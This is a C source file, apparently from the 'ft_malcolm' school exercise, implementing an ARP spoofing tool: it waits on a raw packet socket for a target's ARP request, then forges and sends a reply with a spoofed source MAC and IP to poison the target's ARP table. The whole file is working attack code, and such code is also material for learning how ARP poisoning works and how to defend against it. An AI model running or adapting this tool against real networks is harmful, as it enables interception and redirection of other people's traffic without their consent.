#include "ft_malcolm.h"

/* The target broadcasting "who has <source ip>?" (its sender ip == target ip). */
static int	is_target_request(struct s_arp *arp, t_cfg *cfg)
{
	return (ntohs(arp->opcode) == ARP_REQUEST
		&& mem_eq(arp->spa, cfg->tgt_ip, 4)
		&& mem_eq(arp->tpa, cfg->src_ip, 4));
}

static void	build_reply(uint8_t *buf, t_cfg *cfg)
{
	struct ethhdr	*eth;
	struct s_arp	*arp;

	eth = (struct ethhdr *)buf;
	arp = (struct s_arp *)(buf + sizeof(struct ethhdr));
	ft_memcpy(eth->h_dest, cfg->tgt_mac, 6);
	ft_memcpy(eth->h_source, cfg->src_mac, 6);
	eth->h_proto = htons(ETH_P_ARP);
	arp->htype = htons(1);
	arp->ptype = htons(ETH_P_IP);
	arp->hlen = 6;
	arp->plen = 4;
	arp->opcode = htons(ARP_REPLY);
	ft_memcpy(arp->sha, cfg->src_mac, 6);
	ft_memcpy(arp->spa, cfg->src_ip, 4);
	ft_memcpy(arp->tha, cfg->tgt_mac, 6);
	ft_memcpy(arp->tpa, cfg->tgt_ip, 4);
}

static int	send_reply(t_net *net, t_cfg *cfg)
{
	uint8_t				buf[64];
	struct sockaddr_ll	sll;
	int					len;

	ft_bzero(buf, sizeof buf);
	build_reply(buf, cfg);
	len = sizeof(struct ethhdr) + sizeof(struct s_arp);
	ft_bzero(&sll, sizeof sll);
	sll.sll_family = AF_PACKET;
	sll.sll_protocol = htons(ETH_P_ARP);
	sll.sll_ifindex = net->ifindex;
	sll.sll_halen = 6;
	ft_memcpy(sll.sll_addr, cfg->tgt_mac, 6);
	printf("Now sending an ARP reply to the target address with spoofed "
		"source, please wait...\n");
	if (sendto(net->fd, buf, len, 0, (struct sockaddr *)&sll, sizeof sll) < 0)
		return (fail("sendto", strerror(errno)));
	if (cfg->verbose)
		hexdump("sent ARP reply", buf, len);
	printf("Sent an ARP reply packet, you may now check the arp table on the"
		" target.\n");
	return (0);
}

/* Wait for the target's request, send one spoofed reply, then exit.
   SIGINT sets g_stop and interrupts recvfrom, so Ctrl+C exits cleanly. */
int	run(t_net *net, t_cfg *cfg)
{
	uint8_t			buf[1600];
	struct s_arp	*arp;
	ssize_t			n;

	while (!g_stop)
	{
		n = recvfrom(net->fd, buf, sizeof buf, 0, NULL, NULL);
		if (n < 0 && errno == EINTR)
			break ;
		if (n < 0)
			return (fail("recvfrom", strerror(errno)));
		if ((size_t)n < sizeof(struct ethhdr) + sizeof(struct s_arp))
			continue ;
		arp = (struct s_arp *)(buf + sizeof(struct ethhdr));
		if (!is_target_request(arp, cfg))
			continue ;
		printf("An ARP request has been broadcast.\n");
		print_mac("mac address of request: ", arp->sha);
		print_ip("IP address of request: ", arp->spa);
		if (cfg->verbose)
			hexdump("received ARP request", buf, (int)n);
		if (send_reply(net, cfg) != 0)
			return (1);
		return (printf("Exiting program...\n"), 0);
	}
	return (printf("Exiting program...\n"), 0);
}
